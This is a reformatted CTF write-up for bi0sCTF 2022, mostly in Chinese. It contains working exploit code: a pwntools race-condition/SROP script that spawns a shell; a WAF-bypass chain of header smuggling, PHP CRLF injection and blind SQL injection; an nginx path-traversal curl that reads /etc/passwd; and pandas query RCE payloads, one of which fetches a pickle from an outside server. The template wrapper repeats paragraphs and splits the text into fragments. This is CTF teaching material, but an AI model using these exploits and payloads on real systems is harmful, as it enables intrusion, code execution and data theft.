# bi0sCTF2022 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-138205ECB454D9B9`
> Repository: r3kapig/writeup
> Original path: 20230124-bi0s2022/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20230124-bi0s2022/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 20230124 Bi 0 S 2022
**Difficulty:** 

## Description

本次bi0sCTF 2022属于休闲玩玩,我们获得了第四名.其中有部分题目还是很有趣.现将师傅们的writeup整理如下,长期招新欢迎感兴趣的师傅简历root@r3kapig.com

## Concept

本次bi0sCTF 2022属于休闲玩玩,我们获得了第四名.其中有部分题目还是很有趣.现将师傅们的writeup整理如下,长期招新欢迎感兴趣的师傅简历root@r3kapig.com

## Objective

Reproduce the documented solution for bi0sCTF2022 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Notes:
- Notes: (command 2)
- 审计:
- 审计: (command 2)

## Tools

curl, python, pwntools, gdb, strings, file, docker, pycryptodome, z3, sage

## Phases

### analysis: Notes:

(本题开始看的时间有点晚了,导致没有在比赛时间内完成,赛后整理writeup) 程序启动了两个线程，两个线程共用一段共享内存，然后等待两个线程执行完 漏洞点在于条件竞争，另一个线程可以在检查过后改掉size，从而造成栈溢出 比赛时的问题有三点: 1. 不知道怎么卡条件竞争的时间，爆破影响了数据流 2. 知道泄露Libc，但是返回main函数之后多个相同功能的进程在执行，乱了 3. 想到了SROP，但是当时想的是用read的返回值来控制rax，然后并没有可以直接用的read，只有read_input 条件竞争的时间可以用一次add和encrypt然后sleep(6)来卡，这样可以执行完第一个compare并发送sent，这样就保证了两个线程的时间基本是同步的，而无需爆破，然后sleep(2)通过检查后把size改掉，造成栈溢出 方法1:利用memcpy的参数变化来执行execve 如果控制size为0x3b0，memcpy的三个参数会是这样 结束以后的参数，可以看到rcx和rdx以及rsi的内容都是memcpy可以控制的，而syscall函数里会把rcx给rdx，把rdx给rsi，把rs

```py
from pwn import *

p = process('./notes')
#p=remote('pwn.chall.bi0s.in',37981)
libc=ELF('./libc.so.6')
elf=ELF('./notes')
context.log_level = 'debug'
context.arch = 'amd64'
r = lambda x: p.recv(x)
ra = lambda: p.recvall()
rl = lambda: p.recvline(keepends=True)
ru = lambda x: p.recvuntil(x, drop=True)
sl = lambda x: p.sendline(x)
sa = lambda x, y: p.sendafter(x, y)
sla = lambda x, y: p.sendlineafter(x, y)
ia = lambda: p.interactive()
c = lambda: p.close()
li = lambda x: log.info(x)
db = lambda: gdb.attach(p)
def menu(ch):
    sla('Enter Choice: ',str(ch))
def add(id,name,size,cont):
    sl('1')
    sla('Enter Note ID: ',str(id))
    sa('Enter Note Name:',name)
    sla('Enter Note Size: ',str(size))
    sa('Enter Note Content: ',cont)
def delete(idx):
    menu(2)
    sla('Enter Note ID: ',str(idx))
def show(idx,name,cont):
    menu(3)
    sla('Enter Note ID: ',str(idx))
    sla('Note Name: ',name)
    sla('Enter Note Content: ', cont)
def edit(size,name):
    menu(4)
    sla('Enter Note Size: ',str(size))
    sla('Enter Name: ',name)
def encrypt(idx,cont):
    menu(5)
    sla('Enter Note ID: ',str(idx))
    sla('Enter Note Content: ',cont)

def decrypt(cont):
    return xor(cont, b"2111485077978050")
syscall=0x401bc2
poprdi=0x0000000000401bc0
poprbp=0x00000000004011ed
#gdb.attach(p,'b* 0x401B7A')
add(0,'aaa',0x20,'\x00'*8)
payload='\x00'*0x48+p64(poprdi)+p64(0x3b)+p64(elf.sym['syscall'])+'\x00'*0x330+'/bin/sh\x00'*4
encrypt(0,decrypt(payload))
sleep(6)
add(0,'aaa',0x20,'\x00'*8)
sleep(2)
edit(len(payload),'\x00'*8)
sleep(3)

p.interactive()
```

### analysis: Notes: (command 2)

(本题开始看的时间有点晚了,导致没有在比赛时间内完成,赛后整理writeup) 程序启动了两个线程，两个线程共用一段共享内存，然后等待两个线程执行完 漏洞点在于条件竞争，另一个线程可以在检查过后改掉size，从而造成栈溢出 比赛时的问题有三点: 1. 不知道怎么卡条件竞争的时间，爆破影响了数据流 2. 知道泄露Libc，但是返回main函数之后多个相同功能的进程在执行，乱了 3. 想到了SROP，但是当时想的是用read的返回值来控制rax，然后并没有可以直接用的read，只有read_input 条件竞争的时间可以用一次add和encrypt然后sleep(6)来卡，这样可以执行完第一个compare并发送sent，这样就保证了两个线程的时间基本是同步的，而无需爆破，然后sleep(2)通过检查后把size改掉，造成栈溢出 方法1:利用memcpy的参数变化来执行execve 如果控制size为0x3b0，memcpy的三个参数会是这样 结束以后的参数，可以看到rcx和rdx以及rsi的内容都是memcpy可以控制的，而syscall函数里会把rcx给rdx，把rdx给rsi，把rs

```py
from pwn import *

p = process('./notes')
#p=remote('pwn.chall.bi0s.in',37981)
libc=ELF('./libc.so.6')
elf=ELF('./notes')
context.log_level = 'debug'
context.arch = 'amd64'
r = lambda x: p.recv(x)
ra = lambda: p.recvall()
rl = lambda: p.recvline(keepends=True)
ru = lambda x: p.recvuntil(x, drop=True)
sl = lambda x: p.sendline(x)
sa = lambda x, y: p.sendafter(x, y)
sla = lambda x, y: p.sendlineafter(x, y)
ia = lambda: p.interactive()
c = lambda: p.close()
li = lambda x: log.info(x)
db = lambda: gdb.attach(p)
def menu(ch):
    sla('Enter Choice: ',str(ch))
def add(id,name,size,cont):
    sl('1')
    sla('Enter Note ID: ',str(id))
    sa('Enter Note Name:',name)
    sla('Enter Note Size: ',str(size))
    sa('Enter Note Content: ',cont)
def delete(idx):
    menu(2)
    sla('Enter Note ID: ',str(idx))
def show(idx,name,cont):
    menu(3)
    sla('Enter Note ID: ',str(idx))
    sla('Note Name: ',name)
    sla('Enter Note Content: ', cont)
def edit(size,name):
    menu(4)
    sla('Enter Note Size: ',str(size))
    sla('Enter Name: ',name)
def encrypt(idx,cont):
    menu(5)
    sla('Enter Note ID: ',str(idx))
    sla('Enter Note Content: ',cont)

def decrypt(cont):
    return xor(cont, b"2111485077978050")
syscall=0x401bc2
poprdi=0x0000000000401bc0
poprbp=0x00000000004011ed
gdb.attach(p,'b* 0x401B7A')
add(0,'aaa',0x20,'\x00'*8)
bss= 0x404100
frame = SigreturnFrame(kernel='amd64')
frame.rip = 0x401bc2 # syscall;
frame.rax = 59 # RT_SIGRETURN
frame.rdi = bss # /bin/sh
frame.rsi = 0x404200 # NULL
frame.rdx = 0x404208 # NULL

payload = b"A" * 64 + p64(0) + p64(poprdi) + p64(bss) + p64(0x4013D6) + p64(poprdi) + p64(15) + p64(elf.plt['syscall']) + bytes(frame)
encrypt(0,decrypt(payload))
sleep(6)
add(0,'aaa',0x20,'\x00'*8)
sleep(2)
edit(len(payload),'\x00'*8)
sleep(3)
sla(b"Sent", b"/bin/sh\x00")
sl('/bin/sh\x00')
sl('/bin/sh\x00')
p.interactive()
```

### analysis: 审计:

以下为了方便叙述思路，将调整讲解的顺序，其中会涉及到部分穿插 waf: 这个容器中运行了一个go程序 存在两个路由/与/admin，其中/路由将我们的请求转发到http://app:5000 同时对header中的X-pro-hacker、flag、Token三个字段做了限制 要求X-pro-hacker为空，flag不能出现gimme，Token则是不能有[6]string{"'", "\"", ")", "(", ")","="}这些字符 在python的flask项目中则要求request.headers.get("X-pro-hacker")=="Pro-hacker" and "gimme" in request.headers.get("flag")，注意一个是==一个是in 这里则需要利用go与flask解析的差异性， go当中只获取第一个header的内容， 在flask当中会把header当中的_替换为-，同时如果header双写会用,进行拼接 因此我们如果构造这样的请求，则可以绕过go端的校验 同时在flask眼中以上内容最终会转换为 接下来我们来具体看看flask

```go
package main

import (
        "fmt"
        "log"
        "net/http"
        "net/http/httputil"
        "net/url"
        "strings"
)
var invalid = [6]string{"'", "\"", ")", "(", ")","="}

func ProxyRequestHandler(proxy httputil.ReverseProxy) func(http.ResponseWriter, *http.Request) {
    return func(w http.ResponseWriter, r http.Request) {
                if(r.Header.Get("X-pro-hacker")!=""){
                     fmt.Fprintf(w, "Hello Hacker!\n")
                     return
                }
                if(strings.Contains(r.Header.Get("flag"), "gimme")){
                    fmt.Fprintf(w, "No flag For you!\n")
                    return
                }
                if(r.Header.Get("Token")!=""){
                    for _, x := range invalid {
                            if(strings.Contains(r.Header.Get("Token"), x)){
                                fmt.Fprintf(w, "Hello Hacker!\n")
                                return  
                            }

                        }
                }
                
        proxy.ServeHTTP(w, r)
    }
}

func main() {
        url, err := url.Parse("http://app:5000")
    if err != nil {
        fmt.Println(err)
    }
        proxy := httputil.NewSingleHostReverseProxy(url)

        http.HandleFunc("/", ProxyRequestHandler(proxy))
        http.HandleFunc("/admin", func(w http.ResponseWriter, r *http.Request) {
                fmt.Fprintf(w, "Hello World!\n")
})
        log.Fatal(http.ListenAndServe(":80", nil))
}
```

**Expected:** GET / HTTP/1.1
X-pro-hacker: Pro-hacker
flag: ,gimme
...
Deny from all

### analysis: 审计: (command 2)

以下为了方便叙述思路，将调整讲解的顺序，其中会涉及到部分穿插 waf: 这个容器中运行了一个go程序 存在两个路由/与/admin，其中/路由将我们的请求转发到http://app:5000 同时对header中的X-pro-hacker、flag、Token三个字段做了限制 要求X-pro-hacker为空，flag不能出现gimme，Token则是不能有[6]string{"'", "\"", ")", "(", ")","="}这些字符 在python的flask项目中则要求request.headers.get("X-pro-hacker")=="Pro-hacker" and "gimme" in request.headers.get("flag")，注意一个是==一个是in 这里则需要利用go与flask解析的差异性， go当中只获取第一个header的内容， 在flask当中会把header当中的_替换为-，同时如果header双写会用,进行拼接 因此我们如果构造这样的请求，则可以绕过go端的校验 同时在flask眼中以上内容最终会转换为 接下来我们来具体看看flask

Documented artifact:
GET / HTTP/1.1
X_pro-hacker: Pro-hacker
flag: 
flag: gimme

**Expected:** GET / HTTP/1.1
X-pro-hacker: Pro-hacker
flag: ,gimme
...
Deny from all

### analysis: 审计: (command 3)

以下为了方便叙述思路，将调整讲解的顺序，其中会涉及到部分穿插 waf: 这个容器中运行了一个go程序 存在两个路由/与/admin，其中/路由将我们的请求转发到http://app:5000 同时对header中的X-pro-hacker、flag、Token三个字段做了限制 要求X-pro-hacker为空，flag不能出现gimme，Token则是不能有[6]string{"'", "\"", ")", "(", ")","="}这些字符 在python的flask项目中则要求request.headers.get("X-pro-hacker")=="Pro-hacker" and "gimme" in request.headers.get("flag")，注意一个是==一个是in 这里则需要利用go与flask解析的差异性， go当中只获取第一个header的内容， 在flask当中会把header当中的_替换为-，同时如果header双写会用,进行拼接 因此我们如果构造这样的请求，则可以绕过go端的校验 同时在flask眼中以上内容最终会转换为 接下来我们来具体看看flask

```py
def init_db():
    try: 
        conn = sqlite3.connect(os.path.join(os.path.realpath(os.curdir),'users.db'))
        cursor = conn.cursor()
        result = cursor.executescript(f"""
            CREATE TABLE IF NOT EXISTS users  (
                                                    username  TEXT, 
                                                    token TEXT
                                                );
            CREATE TABLE IF NOT EXISTS flag  (
                                                flag_is_here  TEXT
                                            );                                                  
            Delete from users;
            Delete from flag;
            INSERT INTO users values ('user','some_randomtoken'),
                                    ('admi','some_randomtoken'),
                                    (
                                        'admin',
                                        '{FLAG}'
                                    );
            INSERT INTO flag values ('{FLAG}');
            """)
        conn.commit()
        return True
    except:
        return False
```

**Expected:** GET / HTTP/1.1
X-pro-hacker: Pro-hacker
flag: ,gimme
...
Deny from all

### analysis: SSRF:

既然不能rce，那有什么办法呢？ssrf同时又能控制header 答案在report函数中 可以在网上搜索到这个https://bugs.php.net/bug.php?id=81680 从漏洞描述可以看到妥妥的CRLF注入 When we set "From" field by setting ini setting "from", which is used for "ftp" and "http" file wrapper, it can inject an arbitrary string in the raw socket message. Since the injected string can contain CR-LF sequence(\r\n), this can be used to interrupt the flow of FTP stream or injecting/smuggling an outgoing HTTP request. 同时下面还给了一个简洁的例子，从这里可以看到我们注入的Header在最上方，那么岂不是想控制啥控制啥嘞 为什么不能污染

```php
function report(){
    //report usename
    ini_set("from",$_SESSION['username']);
    file_get_contents('http://localhost/report.php');

}
```

### analysis: SSRF: (command 2)

既然不能rce，那有什么办法呢？ssrf同时又能控制header 答案在report函数中 可以在网上搜索到这个https://bugs.php.net/bug.php?id=81680 从漏洞描述可以看到妥妥的CRLF注入 When we set "From" field by setting ini setting "from", which is used for "ftp" and "http" file wrapper, it can inject an arbitrary string in the raw socket message. Since the injected string can contain CR-LF sequence(\r\n), this can be used to interrupt the flow of FTP stream or injecting/smuggling an outgoing HTTP request. 同时下面还给了一个简洁的例子，从这里可以看到我们注入的Header在最上方，那么岂不是想控制啥控制啥嘞 为什么不能污染

```php
<?php

/**
 * Author: Y4tacker
 */
function report($username){
    ini_set("from",$username);
    file_get_contents('http://ip:1234/report.php');

}

if(isset($_POST['name'])){
    report($_POST['name']);
};
```

### analysis: Exp:

结合完整攻击路径将以上步骤串联起来写出exp

```py
import io
import re
import requests

flag = ''
base_url = 'http://web.chall.bi0s.in:8000'
flag_chars = 'abcdef0123456789'
hijack_tpl = '\r\n'.join([
    'anything',                  # could be anything(including '')
    'X_pro-hacker: Pro-hacker',  # bypass waf, flask will replace underscore with dash
    'flag: bypass-waf',          # the waf only takes the first flag in HTTP header
    'flag: gimme',               # but flask puts headers with the same name into a array
    'Host: just-need-this-header',
    'Content-Type:application/x-www-form-urlencoded',
    'Token: {}',
    'Content-Length: {}',        # with Content-Length set to len(payload)
    '',                          # and 2 CRLFs marking the end of header
    '{}',                        # to control the HTTP body
])

for i in range(9):  # from the challenge description we know len(flag) == 9
    for token in flag_chars:
        with requests.Session() as s:
            sqli = f"user=a',substr((select * from flag),{i + 1},1))-- "
            username = hijack_tpl.format(token, len(sqli), sqli)

            # login
            s.post(f"{base_url}/login.php",
                   data={'username': username, 'submit': ''})

            # create folder
            s.get(f'{base_url}/index.php?new=http:')

            # upload txt
            s.post(f'{base_url}/index.php',
                   data={'path': 'http:', 'submit': ''},
                   files={'file': ('.txt@waf', io.BytesIO())})  # an empty file-like object is ok

            # get txt file name
            txt = re.search(r"@waf'>(?P[^ bypass waf -> blind sqli, fol=. or fol=/
            if 'INDEX' not in s.get(f"{base_url}/view.php?fol=.&file=http://{txt}").text:
                flag += token
                print(f"<REDACTED_FLAG>}}", end='\r')
                break

print()
```

### analysis: 任意文件读取:

这道题的附件很简单，在 nginx.conf 里面可以发现一个任意文件读取： 通过 curl http://instance.chall.bi0s.in:10332/static../etc/passwd --path-as-is 就可以实现任意文件读取。

Documented artifact:
ocation /static {
    alias /static/;
}

### analysis: 探索题目环境:

由于题目附件给的东西很少，所以需要我们自己利用任意文件读取去取环境里面的东西，在靶机的根目录下有三个文件夹 cgi-bin 需要 HTTP 认证暂时先跳过, database 下面是一个 csv，templates 打开有一个 form 提交之后会跳转到一个 404 的路径 http://instance.chall.bi0s.in:10332/templates/search_currency.py?currency_name=a，猜测 cgi-bin 下有一个 search_currency.py，于是通过任意文件读取拿到了 /panda/cgi-bin/search_currency.py 同样的方法可以拿到 server.py: 代码很简单，而且我们能够控制的地方并不多，大概率是通过 df.query() 实现 rce，但在此之前需要先解决 HTTP 认证的问题。

```py
#!/usr/bin/python3

from server import Server
import pandas as pd

try:
    df = pd.read_csv("../database/currency-rates.csv")
    server = Server()
    server.set_header("Content-Type", "text/html")
    params = server.get_params()
    assert "currency_name" in params
    currency_code = params["currency_name"]
    results = df.query(f"currency == '{currency_code}'")
    server.add_body(results.to_html())
    server.send_response()
except Exception as e:
    print("Content-Type: text/html")
    print()
    print("Exception")
    print(str(e))
```

### analysis: 探索题目环境: (command 2)

由于题目附件给的东西很少，所以需要我们自己利用任意文件读取去取环境里面的东西，在靶机的根目录下有三个文件夹 cgi-bin 需要 HTTP 认证暂时先跳过, database 下面是一个 csv，templates 打开有一个 form 提交之后会跳转到一个 404 的路径 http://instance.chall.bi0s.in:10332/templates/search_currency.py?currency_name=a，猜测 cgi-bin 下有一个 search_currency.py，于是通过任意文件读取拿到了 /panda/cgi-bin/search_currency.py 同样的方法可以拿到 server.py: 代码很简单，而且我们能够控制的地方并不多，大概率是通过 df.query() 实现 rce，但在此之前需要先解决 HTTP 认证的问题。

```py
from os import environ

class Server:
    def __init__(self):
        self.response_headers = {}
        self.response_body = ""
        self.post_body = ""
        self.request_method = self.get_var("REQUEST_METHOD")
        self.content_length = 0

    def get_params(self):
        request_uri = self.get_var("REQUEST_URI") if  self.get_var("REQUEST_URI") else ""
        params_dict = {}
        if "?" in request_uri:
            params = request_uri.split("?")[1]
            if "&" in params:
                params = params.split("&")
                for param in params:
                    params_dict[param.split("=")[0]] = param.split("=")[1]
            else:
                params_dict[params.split("=")[0]] = params.split("=")[1]
        return params_dict

    def get_var(self, variable):
        return environ.get(variable)

    def set_header(self, header, value):
        self.response_headers[header] = value

    def add_body(self, value):
        self.response_body += value

    def send_file(self, filename):
        self.response_body += open(filename, "r").read()

    def send_response(self):
        for header in self.response_headers:
            print(f"{header}: {self.response_headers[header]}\n")

        print("\n")
        print(self.response_body)
        print("\n")
```

### exploitation: pandas rce:

在文档(https://pandas.pydata.org/pandas-docs/stable/reference/api/pandas.DataFrame.query.html)中可以看到这样一句话： You can refer to variables in the environment by prefixing them with an ‘@’ character like @a + b. 所以我们可以把引号闭合之后通过 @ 来实现 rce，方法就很多了，但还是有几点要注意一下： 因为是直接通过 nginx 传给 cgi，所以不需要 url 编码 由于 server.py 里面是通过 = 来分割字符的，所以不能在 payload 里面出现 = 这里收集一些 payload： 这些 payload 按照 source 可以分为利用 @ 调用上下文中存在的函数或变量和利用字面量两种，而按照 sink 又可分为直接通过 os.system() ， os.popen() 等直接利用和通过 pickle 利用两类，限制比较少，利用方式很多非常灵活。大多数利用方式都比较常见，下面对 pa

```py
'+@pd.eval('__import__("os").system("ls /")','python','python',True,@pd.__builtins__)+'

a'+(@server.__class__.__init__.__globals__['__spec__'].loader.__init__.__globals__['sys'].modules['os'].popen('ls /').read())#

'and@'pd'.annotations.__class__.__init__.__globals__['__builtins__']['eval']('__import__("os").system("ls > /tmp/test")') or '

'+(@pd.io.common.os.popen('ls > /tmp/ls').read())+'

'|@pd.read_pickle('http://exp-server/output.exploit')|'

'or[].__class__.__base__.__subclasses__()[145].__init__([].__class__.__base__.__subclasses__()[145]).__class__.__name__<'1'or@server.add_body([].__class__.__base__.__subclasses__()[145]._module.sys.modules["subprocess"].check_output(["ls","-l", "/"]).decode()).__class__.__name__<'

'+@__builtins__.exec('import\x20os;raise\x20Exception(os.listdir(\"/\"))')+'
```

## Source

- Repository: `r3kapig/writeup`
- Path: `20230124-bi0s2022/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20230124-bi0s2022/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
